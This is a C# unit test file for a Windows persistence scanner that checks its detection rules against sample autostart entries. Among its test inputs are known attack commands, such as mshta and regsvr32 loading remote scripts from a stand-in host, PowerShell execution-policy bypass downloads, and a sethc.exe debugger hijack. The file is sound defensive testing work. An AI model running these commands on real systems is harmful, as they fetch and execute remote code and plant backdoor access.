using Tracewarden.Core.Model;
using Tracewarden.Core.Rules;
using Tracewarden.Core.Sources;
using Tracewarden.Fixtures;

namespace Tracewarden.Tests;

public sealed class RuleTests
{
    private readonly FixtureMachine _machine = new();

    private string[] RulesFor(string command)
    {
        _machine.Registry.Set(FixtureMachine.UserRun, "Case", command);
        return _machine.Scan().Entries.Single(entry => entry.Name == "Case").Findings.Select(finding => finding.RuleId).ToArray();
    }

    [Theory]
    [InlineData(@"C:\Gone\app.exe", "TW101")]
    [InlineData("no-such-program", "TW105")]
    [InlineData(@"\\server\share\app.exe", "TW204")]
    [InlineData("mshta.exe https://example.test/a.hta", "TW303,TW304")]
    [InlineData("mshta.exe javascript:close()", "TW304")]
    [InlineData("regsvr32.exe /s /i:https://example.test/a.sct scrobj.dll", "TW105,TW303,TW304")]
    [InlineData("powershell.exe -ep bypass -c \"iwr https://example.test\"", "TW303,TW305")]
    [InlineData("powershell.exe -w hidden -c Get-Date", "TW302")]
    [InlineData("powershell.exe -WindowStyle Normal -c Get-Date", "")]
    [InlineData("powershell.exe -enc !!!", "TW301")]
    [InlineData(@"C:\Windows\explorer.exe https://example.test", "")]
    public void ExplainsCommands(string command, string expected)
    {
        Assert.Equal(expected, string.Join(',', RulesFor(command)));
    }

    [Theory]
    [InlineData(SignatureStatus.Trusted, "")]
    [InlineData(SignatureStatus.NotSigned, "TW102")]
    [InlineData(SignatureStatus.HashMismatch, "TW103")]
    [InlineData(SignatureStatus.UntrustedChain, "TW104")]
    [InlineData(SignatureStatus.Expired, "TW104")]
    [InlineData(SignatureStatus.Revoked, "TW104")]
    [InlineData(SignatureStatus.Distrusted, "TW104")]
    [InlineData(SignatureStatus.Error, "")]
    public void ExplainsSignatures(SignatureStatus status, string expected)
    {
        _machine.Files.Add(@"C:\App\app.exe", "app", status, "Someone");

        Assert.Equal(expected, string.Join(',', RulesFor(@"C:\App\app.exe")));
    }

    [Theory]
    [InlineData(@"C:\Users\robin\AppData\Local\App\app.exe", "TW201")]
    [InlineData(@"C:\Users\robin\AppData\Local\Temp\app.exe", "TW202")]
    [InlineData(@"C:\Users\Public\app.exe", "TW202")]
    [InlineData(@"C:\Windows\Temp\app.exe", "TW202")]
    [InlineData(@"C:\Tools\svchost.exe", "TW205")]
    [InlineData(@"C:\Windows\System32\svchost.exe", "")]
    [InlineData(@"C:\Tools\photo.jpg.scr", "TW206")]
    [InlineData(@"C:\Tools\app.v2.exe", "")]
    public void ExplainsLocations(string path, string expected)
    {
        _machine.Files.Add(path, "app", SignatureStatus.Trusted, "Someone");

        Assert.Equal(expected, string.Join(',', RulesFor(path)));
    }

    [Fact]
    public void FlagsAnImpostorThatHostsAnotherFile()
    {
        _machine.Files.Add(@"C:\Tools\rundll32.exe", "fake").Add(@"C:\Tools\lib.dll", "lib", SignatureStatus.Trusted, "Someone");

        Assert.Equal(["TW205"], RulesFor(@"C:\Tools\rundll32.exe C:\Tools\lib.dll,Run"));
    }

    [Fact]
    public void FlagsPrivilegedServicesInProfiles()
    {
        const string path = @"C:\Users\robin\svc.exe";
        _machine.Files.Add(path, "svc", SignatureStatus.Trusted, "Someone");
        _machine.AddService("High", path).AddService("Low", path, account: @"NT AUTHORITY\LocalService");

        var entries = _machine.Scan().Entries;

        Assert.Contains(entries.Single(entry => entry.Name == "High").Findings, finding => finding.RuleId == "TW203");
        Assert.DoesNotContain(entries.Single(entry => entry.Name == "Low").Findings, finding => finding.RuleId == "TW203");
    }

    [Fact]
    public void FlagsUnquotedServicePathsOnlyWithSpaces()
    {
        _machine.Files.Add(@"C:\My App\svc.exe", "svc").Add(@"C:\App\svc.exe", "svc");
        _machine
            .AddService("Unquoted", @"C:\My App\svc.exe -run")
            .AddService("Quoted", "\"C:\\My App\\svc.exe\" -run")
            .AddService("Plain", @"C:\App\svc.exe -run");

        var flagged = _machine.Scan().Entries.Where(entry => entry.Findings.Any(finding => finding.RuleId == "TW306"));

        Assert.Equal("Unquoted", Assert.Single(flagged).Name);
    }

    [Fact]
    public void DefaultWinlogonValuesAreClear()
    {
        Assert.All(_machine.Scan().Entries, entry => Assert.Equal(RiskLevel.Clear, entry.Level));
    }

    [Theory]
    [InlineData("Shell", @"C:\Tools\shell.exe", "TW401")]
    [InlineData("Userinit", @"C:\Windows\explorer.exe", "TW401")]
    [InlineData("Shell", "explorer.exe /extra", "TW401")]
    [InlineData("Taskman", @"C:\Windows\explorer.exe", "TW402")]
    public void FlagsWinlogonChanges(string value, string command, string expected)
    {
        _machine.Registry.Set(FixtureMachine.Winlogon, value, command);

        Assert.Contains(_machine.Scan().Entries.Single(entry => entry.Name == value).Findings, finding => finding.RuleId == expected);
    }

    [Fact]
    public void FlagsAccessibilityHijacks()
    {
        _machine.Registry
            .Set($@"{FixtureMachine.ImageOptions}\sethc.exe", "Debugger", "cmd.exe")
            .Set($@"{FixtureMachine.ImageOptions}\taskmgr.exe", "Debugger", "cmd.exe");

        var entries = _machine.Scan().Entries;

        Assert.Equal(RiskLevel.Critical, entries.Single(entry => entry.Name == "sethc.exe").Level);
        Assert.Equal(RiskLevel.Review, entries.Single(entry => entry.Name == "taskmgr.exe").Level);
    }

    [Theory]
    [InlineData(0, RiskLevel.Clear)]
    [InlineData(1, RiskLevel.Notice)]
    [InlineData(19, RiskLevel.Notice)]
    [InlineData(20, RiskLevel.Review)]
    [InlineData(44, RiskLevel.Review)]
    [InlineData(45, RiskLevel.High)]
    [InlineData(69, RiskLevel.High)]
    [InlineData(70, RiskLevel.Critical)]
    public void MapsScoresToLevels(int score, RiskLevel expected)
    {
        Assert.Equal(expected, RiskScale.LevelOf(score));
    }

    [Fact]
    public void EveryFindingStatesAReasonAndAddsUp()
    {
        var entries = SampleScenario.Later().Entries;

        Assert.All(entries.SelectMany(entry => entry.Findings), finding => Assert.False(string.IsNullOrWhiteSpace(finding.Reason)));
        Assert.All(entries, entry => Assert.Equal(Math.Min(100, entry.Findings.Sum(finding => finding.Points)), entry.Score));
    }

    [Fact]
    public void RuleIdsAreUnique()
    {
        Assert.Equal(RuleCatalog.All.Count, RuleCatalog.All.Select(rule => rule.Id).Distinct().Count());
    }

    [Fact]
    public void TasksOfOtherAccountsAreNotPrivileged()
    {
        const string path = @"C:\Users\robin\job.exe";
        _machine.Files.Add(path, "job", SignatureStatus.Trusted, "Someone");
        _machine.Tasks.Tasks.Add(new RegisteredTask(@"\Mine", TaskXml.Exec(path, user: FixtureMachine.UserSid), true));

        Assert.Equal("TW201", Assert.Single(_machine.Scan().Entries.Single(entry => entry.Name == "Mine").Findings).RuleId);
    }
}
